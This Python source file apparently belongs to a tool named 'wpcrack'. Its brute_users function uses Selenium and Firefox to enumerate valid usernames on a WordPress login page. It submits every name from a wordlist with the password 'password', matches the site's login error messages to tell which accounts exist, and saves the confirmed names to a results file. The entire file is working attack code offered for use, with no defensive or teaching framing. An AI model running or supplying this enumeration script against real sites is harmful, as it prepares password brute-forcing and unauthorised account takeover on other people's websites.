"""
            DO WHAT THE FUCK YOU WANT TO PUBLIC LICENSE
                    Version 2, December 2004

 Copyright (C) 2026 Rickert155 <maksim@webcadev.ru>

 Everyone is permitted to copy and distribute verbatim or modified
 copies of this license document, and changing it is allowed as long
 as the name is changed.

            DO WHAT THE FUCK YOU WANT TO PUBLIC LICENSE
   TERMS AND CONDITIONS FOR COPYING, DISTRIBUTION AND MODIFICATION

  0. You just DO WHAT THE FUCK YOU WANT TO.
"""

import sys
import time
from wpcrack.core.colors import *
from wpcrack.core.core import (
        update_url, 
        get_form_fields, 
        get_wordlist, 
        divide_line,
        get_mode,
        log_info,
        recording_user
        )
from wpcrack.core.driver_firefox import driver_firefox
from wpcrack.triggers import (
        trigger_user_unknown, 
        trigger_user_known,
        trigger_incorrect_password
        )
from selenium.webdriver.common.by import By

def brute_users(data:dict[str]):
    users_file = data["--users"]
    url = data["--url"]
    url = update_url(url=url)
    
    log_info(info=f"start wpcrack: {url}")
    
    form_fields = get_form_fields()
    login_field = form_fields["login"]
    password_field = form_fields["password"]
    submit_button = form_fields["submit"]
    login_error = form_fields["login_error"]
    default_password = "password"

    headless_mode = get_mode()
    driver = None

    users_list = get_wordlist(wordlist_file=users_file)
    if users_list == None:
        text_file_not_found = f"file not found {users_file}"
        sys.exit(f"| {RED}file not found: {BOLD}{users_file}{RESET}")
        log_info(info=text_file_not_found)
    if len(users_list) == 0:
        text_file_empty = f"file empty: {users_file}"
        sys.exit(f"| {RED}file empty: {BOLD}{users_file}{RESET}")
        log_info(info=text_file_empty)

    print(
            f"| {BOLD}url:              {GREEN}{url}{RESET}\n"
            f"| {BOLD}wordlist:         {GREEN}{users_file}{RESET}\n"
            f"| {BOLD}users:            {GREEN}{len(users_list)}{RESET}\n"
            f"| {BOLD}headless mode:    {GREEN}{headless_mode}{RESET}\n"
            f"|{divide_line()[:-1]}"
            )
    
    if "wp_lang=en_US" not in url:
        url = f"{url}?wp_lang=en_US"
    result_file_name = url.split("://")[1].split("/wp-login.php")[0]
    result_file_name = result_file_name.replace("/", "-")
    result_file_name = f"{result_file_name}-brute-users.txt"
    try:
        driver = driver_firefox()
        driver.get(url)
        time.sleep(3)
        
        for count_user, user in enumerate(users_list, start=1):
            print(
                    f"| [{RED}{count_user}{RESET}/{GREEN}{len(users_list)}{RESET}] "
                    f"{GREEN}check username: {user}{RESET}"
                    )
            
            login_input = driver.find_element(By.NAME, login_field)
            password_input = driver.find_element(By.NAME, password_field)
            submit_input = driver.find_element(By.NAME, submit_button)
            
            login_input.send_keys(user)
            password_input.send_keys(default_password)
            submit_input.click()

            try:
                error = driver.find_element(By.ID, login_error).text
            except Exception as err:
                page_source = driver.page_source
                if user not in page_source:
                    sys.exit(f"{RED}unknown error...{RESET}")
                else:
                    recording_user(file_name=result_file_name, user=user)
                    continue
            log_info(info=f"user: {user}, error: {error}")

            trigger = trigger_user_unknown.replace("[USER]", user)
            if trigger in error:
                print(
                        f"| {RED}The form does not disclose "
                        f"the presence of a user on the site{RESET}\n"
                        f"| Trigger: {RED}{BOLD}{trigger}{RESET}"
                        )
                break
            trigger = trigger_user_known.replace("[USER]", user)
            if trigger in error:
                print(
                        f"| {RED}User {BOLD}{user}{RESET} {RED}"
                        f"is not registered on this site{RESET}"
                        )
            trigger = trigger_incorrect_password.replace(
                    "[USER]", user
                    )
            if trigger in error:
                print(
                        f"| {GREEN}USER FOUND: {BOLD}{user}{RESET}"
                        )
                recording_user(file_name=result_file_name, user=user)
    
        if driver:
            driver.quit()

    except KeyboardInterrupt:
        sys.exit(f"\n{RED}Exit...{RESET}")
    except Exception as err:
        if driver:
            driver.quit()
        log_info(info=err)
        sys.exit(f"| {RED}Error: {BOLD}{err}{RESET}")

